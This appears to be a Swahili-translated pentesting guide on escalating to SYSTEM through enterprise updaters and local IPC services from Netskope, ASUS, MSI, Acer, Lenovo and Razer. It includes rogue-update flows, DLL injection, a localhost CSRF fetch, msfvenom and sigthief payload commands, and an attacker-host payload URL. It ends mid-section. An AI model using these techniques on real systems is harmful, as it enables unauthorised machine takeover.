# <span class="translation-source-anchor" id="abusing-enterprise-auto-updaters-and-privileged-ipc-eg-netskope-asus--msi"></span>Matumizi Mabaya ya Visasishaji Otomatiki vya Biashara na IPC yenye Haki za Juu (k.m., Netskope, ASUS na MSI)

{{#include ../../banners/hacktricks-training.md}}

Ukurasa huu unaelezea kwa ujumla aina ya misururu ya kupandisha haki za mtumiaji wa ndani ya Windows inayopatikana katika mawakala na visasishaji vya vifaa vya mwisho vya biashara, ambavyo hufichua kiolesura cha IPC kinachoweza kufikiwa kwa urahisi na mtiririko wa usasishaji wenye haki za juu. Mfano unaowakilisha hali hii ni Netskope Client ya Windows < R129 (CVE-2025-0309), ambapo mtumiaji mwenye haki chache anaweza kulazimisha uandikishaji kwenye seva inayodhibitiwa na mshambulizi, kisha kuwasilisha MSI hasidi ambayo huduma ya SYSTEM huisakinisha.<sup>[[1]](#references)[[2]](#references)[[5]](#references)</sup>

Mawazo muhimu unayoweza kutumia tena dhidi ya bidhaa zinazofanana:
- Tumia vibaya IPC ya localhost ya huduma yenye haki za juu ili kulazimisha kujiandikisha tena au kusanidi upya kuelekezwa kwenye seva ya mshambulizi.
- Tekeleza ncha za usasishaji za muuzaji, wasilisha CA ya Mizizi Inayoaminika bandia, kisha elekeza kisasisishaji kwenye kifurushi hasidi “kilichotiwa saini”.
- Epuka ukaguzi dhaifu wa watia saini (orodha za ruhusa za CN), alama za hiari za digest, na sifa legevu za MSI.
- Ikiwa IPC “imesimbwa kwa njia fiche”, pata ufunguo/IV kutoka kwa vitambulishi vya mashine vinavyosomeka na kila mtu vilivyohifadhiwa kwenye sajili.
- Ikiwa huduma inazuia wapigaji kwa njia ya picha ya programu/jina la mchakato, ingiza msimbo kwenye mchakato ulio kwenye orodha ya ruhusa au anzisha mchakato ukiwa umesimamishwa, kisha anzisha DLL yako kupitia kiraka kidogo cha muktadha wa nyuzi.

Huduma maalum za ndani za TCP zinahitaji ukaguzi uleule wa utambulisho na mipaka ya ingizo, hata zinapohitaji PIN au kitambulisho kingine cha programu. Tambua mchakato na akaunti bora ya huduma inayotumia msikilizaji, kisha kagua jozi/programu na toleo halisi lililosakinishwa na uangalie ikiwa sehemu zinazodhibitiwa na mpigaji hukaguliwa urefu wake kabla ya kunakiliwa kwenye vihifadhi vyenye ukubwa usiobadilika au kutumiwa kuunda amri ya mchakato-tanzu. [Mwongozo wa Microsoft kuhusu kufurika kwa bafa](https://learn.microsoft.com/en-us/windows/win32/secbp/avoiding-buffer-overruns) unaeleza kwa nini ingizo la nje lisilokaguliwa ni hatari katika msimbo asilia wenye mapendeleo. Msikilizaji wa loopback, kitambulisho kilichowekwa moja kwa moja kwenye msimbo, au jina la mchakato pekee havithibitishi uharibifu wa kumbukumbu au utekelezaji wa SYSTEM; ufikikaji, uidhinishaji, njia ya msimbo na hatua za kukabiliana navyo ni masharti tofauti. Fanya uorodheshaji wa kawaida kwa njia tulivu badala ya kutuma ingizo refu la kusababisha kuanguka kwa huduma inayotumika.

---
## <span class="translation-source-anchor" id="1-forcing-enrollment-to-an-attacker-server-via-localhost-ipc"></span>1) Kulazimisha uandikishaji kwenye seva ya mshambulizi kupitia IPC ya localhost

Mawakala wengi huja na mchakato wa kiolesura cha mtumiaji unaozungumza na huduma ya SYSTEM kupitia TCP ya localhost kwa kutumia JSON.

Kilichoonekana katika Netskope:
- Kiolesura: stAgentUI (uadilifu wa chini) ↔ Huduma: stAgentSvc (SYSTEM)
- Kitambulisho cha amri ya IPC 148: IDP_USER_PROVISIONING_WITH_TOKEN

Mtiririko wa unyonyaji:
1) Unda tokeni ya uandikishaji ya JWT ambayo madai yake hudhibiti seva pangishi ya nyuma (k.m., AddonUrl). Tumia alg=None ili saini isihitajike.
2) Tuma ujumbe wa IPC unaoanzisha amri ya utoaji, pamoja na JWT na jina la mpangaji wako:

```json
{
  "148": {
    "idpTokenValue": "<JWT with AddonUrl=attacker-host; header alg=None>",
    "tenantName": "TestOrg"
  }
}
```

3) Huduma huanza kuwasiliana na seva yako bandia kwa ajili ya uandikishaji/us konfigurishaji, kwa mfano:
- /v1/externalhost?service=enrollment
- /config/user/getbrandingbyemail

Notes:
- Ikiwa uthibitishaji wa mpigaji simu unategemea njia/jina, anzisha ombi kutoka kwa faili ya programu ya muuzaji iliyo kwenye orodha ya kuruhusiwa (angalia §4).<sup>[[1]](#references)[[2]](#references)</sup>

### <span class="translation-source-anchor" id="network-exposed-management-ipc"></span>IPC ya usimamizi inayofikiwa kupitia mtandao

Mpaka huu wa uaminifu hauishii kila mara kwenye localhost. Katika kisa kilichoripotiwa cha MyReport Updater 2.1.1, huduma ya `LocalSystem` ilisikiliza kwenye violesura vyote na kukubali mabadiliko ya usanidi wa gRPC bila uthibitishaji kwa ajili ya seva pangishi ya marejeo, mlango na hali ya uendeshaji. Ufikiaji wa mtandao kwa msikilizaji na ufikiaji wa kutoka kwa huduma kwenda kwenye marejeo yaliyochaguliwa vilihitajika kwa toleo la mbali. Tathmini haya kando na swali la iwapo mtiririko wa baadaye wa kifurushi unaweza kuvuka mpaka wa uandishi wa faili.<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-hijacking-the-update-channel-to-run-code-as-system"></span>2) Kuteka nyara chaneli ya masasisho ili kutekeleza msimbo kama SYSTEM

Mteja akishawasiliana na seva yako, tekeleza endpoint zinazotarajiwa na uelekeze mteja kwenye MSI ya mshambulizi. Mfuatano wa kawaida:

1) /v2/config/org/clientconfig → Rejesha usanidi wa JSON wenye muda mfupi sana wa kusasisha, kwa mfano:
```json
{
  "clientUpdate": { "updateIntervalInMin": 1 },
  "check_msi_digest": false
}
```
2) /config/ca/cert → Rejesha cheti cha PEM CA. Huduma hukisakinisha kwenye hifadhi ya Trusted Root ya Mashine ya Ndani.
3) /v2/checkupdate → Toa metadata inayoelekeza kwenye MSI hasidi na toleo la kughushi.

Kukwepa ukaguzi wa kawaida unaoonekana kwenye matukio halisi:
- Orodha ya kuruhusiwa ya CN ya mtiaji sahihi: huduma inaweza kuangalia tu kwamba CN ya Subject ni “netSkope Inc” au “Netskope, Inc.”. CA yako ghushi inaweza kutoa cheti cha mwisho chenye CN hiyo na kusaini MSI.
- Sifa ya CERT_DIGEST: jumuisha sifa isiyo na madhara ya MSI inayoitwa CERT_DIGEST. Hakuna utekelezaji wa ukaguzi wakati wa usakinishaji.
- Utekelezaji wa hiari wa ukaguzi wa digest: bendera ya usanidi (kwa mfano, check_msi_digest=false) huzima uthibitishaji wa ziada wa kriptografia.

Matokeo: huduma ya SYSTEM husakinisha MSI yako kutoka
C:\ProgramData\Netskope\stAgent\data\*.msi
na kutekeleza msimbo wowote kama NT AUTHORITY\SYSTEM.<sup>[[1]](#references)[[2]](#references)</sup>

Funzo la kukwepa kiraka: muuzaji akijibu kwa kuweka kwenye orodha ya kuruhusiwa seti ndogo ya vikoa “vinavyoaminika” badala ya kuthibitisha chanzo cha sasisho kwa njia ya kriptografia, tafuta vielekezaji upya au proksi za nyuma zinazomilikiwa na muuzaji ambazo bado hukuruhusu kuelekeza trafiki. Kwa kisa cha Netskope, utafiti wa umma uliochapishwa baadaye ulionyesha kwamba orodha ya kuruhusiwa ya enzi ya R129 bado ingeweza kutumiwa vibaya kupitia `rproxy.goskope.com`, ambayo iliprokisi maudhui ya Azure App Service yaliyodhibitiwa na mshambulizi. Chukulia orodha za kuruhusu majina ya seva pangishi kama kikwazo cha muda, si mpaka wa uaminifu.<sup>[[14]](#references)</sup>

Aina nyingine ya hitilafu ni **metadata ya kifurushi inayojilingana yenyewe lakini haijathibitishwa**. Katika kisa cha MyReport, marejeo yaliyodhibitiwa na mshambulizi yalitoa jalada lililobadilishwa, huku mpatanishi akibadilisha thamani za digest ya MD5 na ukubwa wa muuzaji kabla hazijafika kwenye kisasaishaji. Kulinganisha thamani hizo kulikagua ulinganifu wa majibu, si asili ya muuzaji; hakukuwa na haja ya mgongano wa MD5. Kisha, saraka ya usakinishaji iliyochaguliwa na mpigaji simu ilifanya uchimbuaji wenye ruhusa za juu kuwa mpaka wa uandishi wa faili. Primitive ya kupakia DLL inayotokana na hilo imefafanuliwa chini ya [kuunganisha uandishi wa faili kiholela na utekaji nyara wa DLL](dll-hijacking/#chaining-an-arbitrary-file-write-into-a-missing-dll-hijack).<sup>[[16]](#references)</sup>

---
## <span class="translation-source-anchor" id="3-forging-encrypted-ipc-requests-when-present"></span>3) Kutengeneza maombi ya IPC yaliyosimbwa kwa njia fiche (yanapopatikana)

Kuanzia R127, Netskope ilifunga JSON ya IPC ndani ya sehemu ya encryptData inayofanana na Base64. Uchunguzi wa uhandisi wa kinyume ulionyesha AES yenye ufunguo/IV iliyotokana na thamani za sajili ambazo mtumiaji yeyote anaweza kusoma:
- Ufunguo = HKLM\SOFTWARE\NetSkope\Provisioning\nsdeviceidnew
- IV  = HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\ProductID

Washambuliaji wanaweza kutengeneza upya usimbaji fiche na kutuma amri halali zilizosimbwa kutoka kwa akaunti ya mtumiaji wa kawaida.<sup>[[1]](#references)[[2]](#references)</sup> Dokezo la jumla: ikiwa wakala anaanza ghafla “kusimba” IPC yake, tafuta vitambulisho vya kifaa, GUID za bidhaa na vitambulisho vya usakinishaji katika HKLM kama nyenzo.

---
## <span class="translation-source-anchor" id="4-bypassing-ipc-caller-allow-lists-pathname-checks"></span>4) Kukwepa orodha za kuruhusiwa za wapigaji wa IPC (ukaguzi wa njia/jina)

Baadhi ya huduma hujaribu kuthibitisha utambulisho wa mhusika mwingine kwa kupata PID ya muunganisho wa TCP na kulinganisha njia/jina la picha ya programu na faili zinazotekelezeka za muuzaji zilizo kwenye orodha ya kuruhusiwa chini ya Program Files (kwa mfano, stagentui.exe, bwansvc.exe, epdlp.exe).

Njia mbili za vitendo za kukwepa:
- Kuingiza DLL kwenye mchakato ulio kwenye orodha ya kuruhusiwa (kwa mfano, nsdiag.exe) na kuwasilisha IPC kupitia proksi kutoka ndani yake.
- Anzisha faili inayotekelezeka iliyo kwenye orodha ya kuruhusiwa ikiwa imesimamishwa, kisha anzisha DLL yako ya proksi bila CreateRemoteThread (tazama §5) ili kutimiza sheria za kuzuia uharibifu zinazotekelezwa na kiendeshi.<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="5-tamper-protection-friendly-injection-suspended-process--ntcontinue-patch"></span>5) Uingizaji unaozingatia ulinzi dhidi ya uharibifu: mchakato uliosimamishwa + kiraka cha NtContinue

Bidhaa mara nyingi hujumuisha kiendeshi cha minifilter/OB callbacks (kwa mfano, Stadrv) ili kuondoa haki hatari kutoka kwa vipini vya michakato iliyolindwa:
- Mchakato: huondoa PROCESS_TERMINATE, PROCESS_CREATE_THREAD, PROCESS_VM_READ, PROCESS_DUP_HANDLE, PROCESS_SUSPEND_RESUME
- Uzi: huzuia ruhusa hadi THREAD_GET_CONTEXT, THREAD_QUERY_LIMITED_INFORMATION, THREAD_RESUME, SYNCHRONIZE

Kipakiaji cha kuaminika cha hali ya mtumiaji kinachozingatia vizuizi hivi:
1) Tumia CreateProcess kuanzisha faili inayotekelezeka ya muuzaji kwa CREATE_SUSPENDED.
2) Pata vipini ambavyo bado unaruhusiwa kutumia: PROCESS_VM_WRITE | PROCESS_VM_OPERATION kwenye mchakato, na kipini cha uzi chenye THREAD_GET_CONTEXT/THREAD_SET_CONTEXT (au THREAD_RESUME pekee ikiwa utaweka kiraka kwenye msimbo katika RIP inayojulikana).
3) Andika juu ya ntdll!NtContinue (au thunk nyingine ya mapema ambayo imehakikishwa kupakiwa kwenye ramani) kwa stub fupi inayopiga LoadLibraryW kwenye njia ya DLL yako, kisha kuruka kurudi.
4) Tumia ResumeThread kuanzisha stub yako ndani ya mchakato na kupakia DLL yako.

Kwa kuwa hukuwahi kutumia PROCESS_CREATE_THREAD au PROCESS_SUSPEND_RESUME kwenye mchakato uliokuwa tayari umelindwa (uliuanzisha wewe mwenyewe), sera ya kiendeshi inatimizwa.<sup>[[1]](#references)[[2]](#references)</sup>

---
## <span class="translation-source-anchor" id="6-practical-tooling"></span>6) Zana za vitendo
- NachoVPN (programu-jalizi ya Netskope) huendesha kiotomatiki CA hasidi, utiaji sahihi hasidi wa MSI, na hutoa vituo vinavyohitajika: /v2/config/org/clientconfig, /config/ca/cert, /v2/checkupdate.<sup>[[3]](#references)</sup>
- UpSkope ni mteja maalum wa IPC anayetengeneza ujumbe wowote wa IPC (unaoweza kusimbwa kwa AES kwa hiari) na kujumuisha uingizaji kupitia mchakato uliosimamishwa ili ujumbe utoke kwenye faili inayotekelezeka iliyo kwenye orodha ya kuruhusiwa.<sup>[[4]](#references)</sup>

## <span class="translation-source-anchor" id="7-fast-triage-workflow-for-unknown-updateripc-surfaces"></span>7) Mtiririko wa haraka wa uchunguzi wa awali kwa nyuso zisizojulikana za visasisha/IPC

Unapokutana na wakala mpya wa endpoint au kifurushi cha “msaidizi” wa ubao mama, mtiririko mfupi wa kazi kwa kawaida unatosha kutambua kama unachunguza lengwa linaloweza kuwa zuri la privesc:<sup>[[6]](#references)</sup>

1) Orodhesha wasikilizaji wa loopback na uwahusishe na michakato ya mtengenezaji:

```powershell
Get-NetTCPConnection -State Listen |
  Where-Object {$_.LocalAddress -in @('127.0.0.1', '::1', '0.0.0.0', '::')} |
  Select-Object LocalAddress,LocalPort,OwningProcess,
    @{n='Process';e={(Get-Process -Id $_.OwningProcess -ErrorAction SilentlyContinue).Path}}
```

2) Orodhesha mabomba yenye majina yanayoweza kuwa lengwa:

```powershell
[System.IO.Directory]::GetFiles("\\.\pipe\") | Select-String -Pattern 'asus|msi|razer|acer|agent|update'
```

3) Chunguza data ya uelekezaji inayohifadhiwa kwenye sajili na kutumiwa na seva za IPC zinazotegemea programu-jalizi:

```powershell
Get-ChildItem 'HKLM:\SOFTWARE\WOW6432Node\MSI\MSI Center\Component' |
  Select-Object PSChildName
```

4) Kwanza, toa majina ya endpoint, funguo za JSON na vitambulisho vya amri kutoka kwa programu ya mteja ya user-mode. Violesura vya mbele vya Electron/.NET vilivyofungwa mara nyingi hufichua schema nzima:

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.js','C:\Program Files\Vendor\**\*.dll' `
  -Pattern '127.0.0.1|localhost|UpdateApp|checkupdate|NamedPipe|LaunchProcess|Origin'
```

5) Tafuta sharti halisi la uaminifu, si njia ya msimbo tu ambayo hatimaye huzindua mchakato:

```powershell
Select-String -Path 'C:\Program Files\Vendor\**\*.exe','C:\Program Files\Vendor\**\*.dll','C:\Program Files\Vendor\**\*.js' `
  -Pattern 'WinVerifyTrust|CryptQueryObject|Origin|Referer|Subject|CN=|ExecuteTask|LaunchProcess|CreateProcessAsUser'
```

Miundo inayofaa kupewa kipaumbele:
- `CryptQueryObject`/uchanganuzi wa cheti bila `WinVerifyTrust` kwa kawaida humaanisha kuwa “cheti kipo” kilichukuliwa kuwa “cheti kinaaminika”, na hivyo kuruhusu uundaji wa nakala za cheti au hila nyingine za kujifanya mtia saini.
- Ukaguzi wa sehemu ndogo ya maandishi/mwisho wa mfuatano kwa `Origin`, `Referer`, URL za upakuaji, majina ya michakato au CN za watia saini si uthibitishaji. `contains(".vendor.com")` kwa kawaida inaweza kutumiwa vibaya kupitia vikoa vinavyofanana vinavyodhibitiwa na mshambulizi.
- Ikiwa GUI yenye haki za chini ndiyo huamua “faili inaaminika” na wakala wa SYSTEM hutumia tu matokeo hayo, kurekebisha au kutekeleza upya DLL/JS ya upande wa mteja mara nyingi hupita kabisa kizuizi hicho (uthibitishaji uliogawanywa kwa mtindo wa Razer).
- Ikiwa wakala anakili payload kwenye `%TEMP%`/`C:\Windows\Temp` kisha anaihalalisha au kuipanga kutoka eneo hilo, jaribu mara moja nafasi za uingizwaji za TOCTOU na moduli za programu-jalizi jirani zinazotoa vifungashio mbadala vya `ExecuteTask()` vyenye ukaguzi dhaifu zaidi.<sup>[[6]](#references)</sup>

Kwa malengo yanayotumia sana mabomba yenye majina, PipeViewer ni njia ya haraka ya kuona DACL dhaifu na mabomba yanayofikiwa kwa mbali kabla ya kuanza kuchunguza itifaki kwa kina.<sup>[[11]](#references)</sup>

Ikiwa lengwa huwathibitisha wapigaji kwa PID, njia ya picha au jina la mchakato pekee, chukulia hilo kama kikwazo kidogo badala ya mpaka wa usalama: kuingiza msimbo kwenye mteja halali, au kuanzisha muunganisho kutoka kwa mchakato ulio kwenye orodha iliyoruhusiwa, mara nyingi kunatosha kupita ukaguzi wa seva. Kwa mabomba yenye majina hasa, [ukurasa huu kuhusu uigaji wa mteja na matumizi mabaya ya bomba](named-pipe-client-impersonation.md) unaeleza mbinu hiyo kwa kina zaidi.

Kwa **wakala wa usafishaji au urejeshaji** wenye mapendeleo, kagua mpaka wa uaminifu wa njia pamoja na ACL ya bomba. Mpigaji mwenye mapendeleo ya chini anaweza kuchagua mahali pa kurejeshea au kubadilisha jina la kifaa cha chelezo kilichowekwa kwenye saraka ya pamoja, hata wakati programu ya huduma na saraka yake ya usakinishaji vinalindwa. Thibitisha kando kwamba mpigaji anaweza kufikia amri ya urejeshaji, kurekebisha ingizo au jina la faili lililowekwa hasa, kwamba wakala huendeshwa kwa utambulisho wa juu zaidi, na kwamba operesheni yake ya urejeshaji huandika kweli kwenye njia iliyolindwa iliyochaguliwa. Saraka ya maandalizi inayoweza kuandikwa au bomba linalosomeka pekee havithibitishi uwezekano wa kuandika kiholela kwa mapendeleo ya juu; ulinganishaji wa lengwa na tabia ya huduma vinahitaji kukaguliwa kwa msimbo au kujaribiwa kwa udhibiti. Usiendeshe amri ya usafishaji isiyojulikana wakati wa uchunguzi usioingilia mfumo, kwa kuwa inaweza kufuta faili za mtumiaji.

---
## <span class="translation-source-anchor" id="8-modular-add-in-brokers-authenticated-only-by-vendor-signatures-lenovo-vantage-pattern"></span>8) Mawakala wa programu-jalizi za moduli wanaothibitisha kwa sahihi za mtengenezaji pekee (muundo wa Lenovo Vantage)

Tofauti mpya zaidi inayofaa kutafutwa ni **wakala wa RPC wa mteja aliyesainiwa**: mchakato wa kompyuta wa Lenovo uliosainiwa wenye mapendeleo ya chini huwasiliana na huduma ya SYSTEM, nayo huelekeza amri za JSON kwenye seti ya programu-jalizi zilizoelezwa kwa XML chini ya `%ProgramData%`. Mara tu utekelezaji wa msimbo unapopatikana **ndani ya mteja yeyote aliyekubaliwa na kusainiwa**, kila mkataba wa `runas="system"` huwa sehemu ya eneo lako la mashambulizi.<sup>[[15]](#references)</sup>

Mbinu zenye thamani kubwa zilizoonekana katika utafiti wa Lenovo Vantage:
- **Kumwamini mpigaji kwa sababu amesainiwa na mtengenezaji**: watafiti walipata muktadha uliothibitishwa kwa kunakili EXE iliyosainiwa na Lenovo kwenye saraka inayoweza kuandikwa na kukidhi sharti la upakiaji wa pembeni wa DLL (`profapi.dll`), hivyo msimbo wa kiholela ukaendeshwa ndani ya mteja ambaye huduma tayari ilikuwa inamwamini.
- **Ugunduzi wa eneo la mashambulizi unaoongozwa na manifest**: programu-jalizi hutangazwa chini ya `C:\ProgramData\Lenovo\Vantage\Addins\*.xml`; mikataba kadhaa hutekelezwa kama `SYSTEM`, kwa hiyo kuorodhesha manifest hizo mara nyingi hufichua vitendo halisi vyenye ruhusa za juu haraka kuliko kugeuza uhandisi wa broker yenyewe.
- **Hitilafu za kila amri nyuma ya chaneli iliyothibitishwa**: ukiwa ndani ya mteja anayeaminika, tafiti za umma zilipata masharti ya kupita njia + hali za mbio katika amri za kusasisha/kusakinisha, matumizi mabaya ya SQL ghafi katika hifadhidata za mipangilio yenye ruhusa za juu, na ukaguzi wa njia za sajili unaotegemea sehemu ya maandishi uliowezesha kuandika nje ya hive iliyokusudiwa.

Upelelezi unaofaa kwenye lengwa:

```powershell
Get-ChildItem "$env:ProgramData\Lenovo\Vantage\Addins" -Filter *.xml |
  Select-String -Pattern 'runas="system"|<name>|<namespace>'
```

```powershell
Select-String -Path 'C:\Program Files\Lenovo\**\*.dll','C:\Program Files\Lenovo\**\*.exe' `
  -Pattern 'contract|command|payload|DeleteTable|DeleteSetting|Set-KeyChildren|DownloadAndInstallAppComponent|InstallOnly'
```

Funzo la vitendo: kila wakati kundi la zana saidizi linapofichua broker inayothibitisha kwanza **mchakato wa mpigaji** kisha kutuma maombi kwa amri nyingi za programu-jalizi/viongezi, usiishie baada ya kukwepa ukaguzi wa uaminifu wa mlango wa mbele. Toa jedwali la manifest/mkataba na fanya fuzzing ya kila amri yenye ruhusa za juu kivyake; kwa kawaida chaneli iliyothibitishwa huficha hitilafu kadhaa za hatua ya pili.

---
## <span class="translation-source-anchor" id="1-browser-to-localhost-csrf-against-privileged-http-apis-asus-driverhub"></span>1) CSRF kutoka kivinjari kwenda localhost dhidi ya API za HTTP zenye ruhusa za juu (ASUS DriverHub)

DriverHub husambaza huduma ya HTTP ya hali ya mtumiaji (ADU.exe) kwenye 127.0.0.1:53000 inayotarajia simu za kivinjari zinazotoka kwa https://driverhub.asus.com. Kichujio cha origin hutekeleza tu `string_contains(".asus.com")` kwenye kichwa cha Origin na kwenye URL za upakuaji zinazofichuliwa na `/asus/v1.0/*`. Kwa hiyo, seva pangishi yoyote inayodhibitiwa na mshambulizi, kama vile `https://driverhub.asus.com.attacker.tld`, hupita ukaguzi na inaweza kutuma maombi yanayobadilisha hali kupitia JavaScript.<sup>[[6]](#references)</sup> Angalia [Misingi ya CSRF](../../pentesting-web/csrf-cross-site-request-forgery.md) kwa mifumo zaidi ya kukwepa.

Mtiririko wa vitendo:
1) Sajili kikoa chenye `.asus.com` ndani ya jina lake na upange ukurasa hatari wa wavuti hapo.
2) Tumia `fetch` au XHR kuita endpoint yenye ruhusa za juu (kwa mfano, `Reboot`, `UpdateApp`) kwenye `http://127.0.0.1:53000`.
3) Tuma mwili wa JSON unaotarajiwa na kishughulikiaji – JavaScript ya frontend iliyofungwa inaonyesha muundo hapa chini.

```javascript
fetch("http://127.0.0.1:53000/asus/v1.0/Reboot", {
  method: "POST",
  headers: { "Content-Type": "application/json" },
  body: JSON.stringify({ Event: [{ Cmd: "Reboot" }] })
});
```

Hata CLI ya PowerShell iliyoonyeshwa hapa chini hufaulu kichwa cha Origin kinapoghushiwa kiwe thamani inayoaminika:

```powershell
Invoke-WebRequest -Uri "http://127.0.0.1:53000/asus/v1.0/Reboot" -Method Post \
  -Headers @{Origin="https://driverhub.asus.com"; "Content-Type"="application/json"} \
  -Body (@{Event=@(@{Cmd="Reboot"})}|ConvertTo-Json)
```

Kwa hiyo, kutembelea tovuti ya mshambulizi kupitia kivinjari huwa CSRF ya ndani kwa mbofyo 1 (au mbofyo 0 kupitia `onload`) inayowasha zana saidizi ya SYSTEM.

---
## <span class="translation-source-anchor" id="2-insecure-code-signing-verification--certificate-cloning-asus-updateapp"></span>2) Uthibitishaji usio salama wa saini ya msimbo na uigaji wa cheti (ASUS UpdateApp)

`/asus/v1.0/UpdateApp` hupakua vitekelezaji vyovyote vilivyobainishwa kwenye mwili wa JSON na kuviweka kwenye akiba katika `C:\ProgramData\ASUS\AsusDriverHub\SupportTemp`. Uthibitishaji wa URL ya upakuaji hutumia tena mantiki ileile ya ulinganishaji wa sehemu ya maandishi, kwa hiyo `http://updates.asus.com.attacker.tld:8000/payload.exe` hukubaliwa. Baada ya upakuaji, ADU.exe hukagua tu kwamba PE ina saini na kwamba mfuatano wa Subject unalingana na ASUS kabla ya kuiendesha – hakuna `WinVerifyTrust`, wala uthibitishaji wa mnyororo.

Ili kugeuza mtiririko huu kuwa shambulizi:
1) Unda payload (kwa mfano, `msfvenom -p windows/exec CMD=notepad.exe -f exe -o payload.exe`).
2) Nakili saini ya ASUS ndani yake (kwa mfano, `python sigthief.py -i ASUS-DriverHub-Installer.exe -t payload.exe -o pwn.exe`).
3) Weka `pwn.exe` kwenye kikoa bandia kinachofanana na `.asus.com` na uanzishe UpdateApp kupitia CSRF ya kivinjari iliyoelezwa hapo juu.

Kwa sababu vichujio vya Origin na URL hutegemea ulinganifu wa sehemu ya mfuatano, na ukaguzi wa mtia saini hulinganisha mifuatano pekee, DriverHub hupakua na kutekeleza faili hasidi ya mshambulizi kwa mamlaka yake ya juu.<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="1-toctou-inside-updater-copyexecute-paths-msi-center-cmd_autoupdatesdk"></span>1) TOCTOU ndani ya njia za kunakili/kutekeleza za kisasishaji (MSI Center CMD_AutoUpdateSDK)

Huduma ya SYSTEM ya MSI Center hufichua itifaki ya TCP ambapo kila fremu ni `4-byte ComponentID || 8-byte CommandID || ASCII arguments`. Kipengele kikuu (Component ID `0f 27 00 00`) huja na `CMD_AutoUpdateSDK = {05 03 01 08 FF FF FF FC}`. Kishughulikiaji chake:
1) Hunakili faili inayoweza kutekelezwa iliyotolewa hadi `C:\Windows\Temp\MSI Center SDK.exe`.
2) Huthibitisha sahihi kupitia `CS_CommonAPI.EX_CA::Verify` (mada ya cheti lazima iwe sawa na “MICRO-STAR INTERNATIONAL CO., LTD.” na `WinVerifyTrust` ifanikiwe).
3) Huunda jukumu lililoratibiwa linaloendesha faili ya muda kama SYSTEM kwa hoja zinazodhibitiwa na mshambulizi.

Faili iliyonakiliwa haifungwi kati ya uthibitishaji na `ExecuteTask()`. Mshambulizi anaweza:
- Kutuma Fremu A inayoelekeza kwenye faili halali inayotekelezeka iliyotiwa saini na MSI (kuhakikisha ukaguzi wa sahihi unafaulu na jukumu linawekwa kwenye foleni).
- Kushindana nayo kwa kutuma tena ujumbe wa Fremu B unaoelekeza kwenye programu hasidi, na kubatilisha `MSI Center SDK.exe` mara tu baada ya uthibitishaji kukamilika.

Kiratibu kinapoanzisha jukumu, hutekeleza programu iliyobatilishwa kama SYSTEM licha ya kuwa faili asilia ndiyo iliyothibitishwa. Unyonyaji unaotegemeka hutumia goroutine/nyuzi mbili zinazotuma CMD_AutoUpdateSDK mara kwa mara hadi dirisha la TOCTOU lishindwe.<sup>[[6]](#references)</sup>

---
## <span class="translation-source-anchor" id="2-abusing-custom-system-level-ipc--impersonation-msi-center--acer-control-centre"></span>2) Kutumia vibaya IPC maalum ya kiwango cha SYSTEM na uigaji wa utambulisho (MSI Center + Acer Control Centre)

### <span class="translation-source-anchor" id="msi-center-tcp-command-sets"></span>Seti za amri za TCP za MSI Center
- Kila programu-jalizi/DLL inayopakiwa na `MSI.CentralServer.exe` hupokea Component ID inayohifadhiwa chini ya `HKLM\SOFTWARE\MSI\MSI_CentralServer`. Baiti 4 za kwanza za fremu huchagua kipengele hicho, hivyo washambuliaji wanaweza kuelekeza amri kwenye moduli zozote.
- Programu-jalizi zinaweza kufafanua vianzishaji vyao vya kazi. `Support\API_Support.dll` hufichua `CMD_Common_RunAMDVbFlashSetup = {05 03 01 08 01 00 03 03}` na hupiga moja kwa moja `API_Support.EX_Task::ExecuteTask()` bila **uthibitishaji wa sahihi** – mtumiaji yeyote wa ndani anaweza kuielekeza kwenye `C:\Users\<user>\Desktop\payload.exe` na kupata utekelezaji wa SYSTEM kwa uhakika.
- Kunasa trafiki ya loopback kwa Wireshark au kuchunguza faili za .NET za jozi kwenye dnSpy hufichua haraka ulinganifu wa Component ↔ amri; kisha wateja maalum wa Go/Python wanaweza kucheza tena fremu.<sup>[[6]](#references)</sup>

### <span class="translation-source-anchor" id="acer-control-centre-named-pipes--impersonation-levels"></span>Mabomba yenye majina ya Acer Control Centre na viwango vya uigaji wa utambulisho
- `ACCSvc.exe` (SYSTEM) hufichua `\\.\pipe\treadstone_service_LightMode`, na ACL yake ya hiari huruhusu wateja wa mbali (kwa mfano, `\\TARGET\pipe\treadstone_service_LightMode`). Kutuma kitambulisho cha amri `7` pamoja na njia ya faili huanzisha utaratibu wa huduma wa kuanzisha mchakato.
- Maktaba ya mteja husimba baiti ya kikomo maalum (113) pamoja na hoja. Uchunguzi wa mienendo kwa Frida/`TsDotNetLib` (tazama [Zana za Uhandisi wa Kugeuza na Mbinu za Msingi](../../reversing/reversing-tools-basic-methods/README.md) kwa vidokezo vya uchunguzi) unaonyesha kuwa kishughulikiaji asilia hupanga thamani hii kuwa `SECURITY_IMPERSONATION_LEVEL` na SID ya kiwango cha uadilifu kabla ya kuita `CreateProcessAsUser`.
- Kubadilisha 113 (`0x71`) na 114 (`0x72`) hupeleka kwenye tawi la jumla linalohifadhi tokeni kamili ya SYSTEM na kuweka SID ya uadilifu wa juu (`S-1-16-12288`). Kwa hiyo, faili inayozinduliwa hutumika kama SYSTEM isiyo na vizuizi, ndani ya mashine na kati ya mashine.
- Changanya hilo na alama ya kisakinishi iliyofichuliwa (`Setup.exe -nocheck`) ili kusakinisha ACC hata kwenye VM za maabara na kujaribu bomba bila maunzi ya mtengenezaji.<sup>[[6]](#references)</sup>

Hitilafu hizi za IPC zinaonyesha kwa nini huduma za localhost lazima zilazimishe uthibitishaji wa pande zote (SID za ALPC, vichujio vya `ImpersonationLevel=Impersonation`, uchujaji wa tokeni), na kwa nini kila kisadiaji cha moduli cha “kuendesha faili yoyote inayoweza kutekelezwa” lazima kitumie uthibitishaji uleule wa mtia saini.

---
## <span class="translation-source-anchor" id="3-comipc-elevator-helpers-backed-by-weak-user-mode-validation-razer-synapse-4"></span>3) Vifaa saidizi vya COM/IPC vya “elevator” vinavyotegemea uthibitishaji dhaifu katika hali ya mtumiaji (Razer Synapse 4)

Razer Synapse 4 iliongeza mtindo mwingine muhimu katika familia hii: mtumiaji mwenye ruhusa chache anaweza kuiomba COM helper izindue mchakato kupitia `RzUtility.Elevator`, huku uamuzi wa uaminifu ukikabidhiwa kwa DLL ya hali ya mtumiaji (`simple_service.dll`) badala ya kutekelezwa kwa uthabiti ndani ya mpaka wa ruhusa za juu.

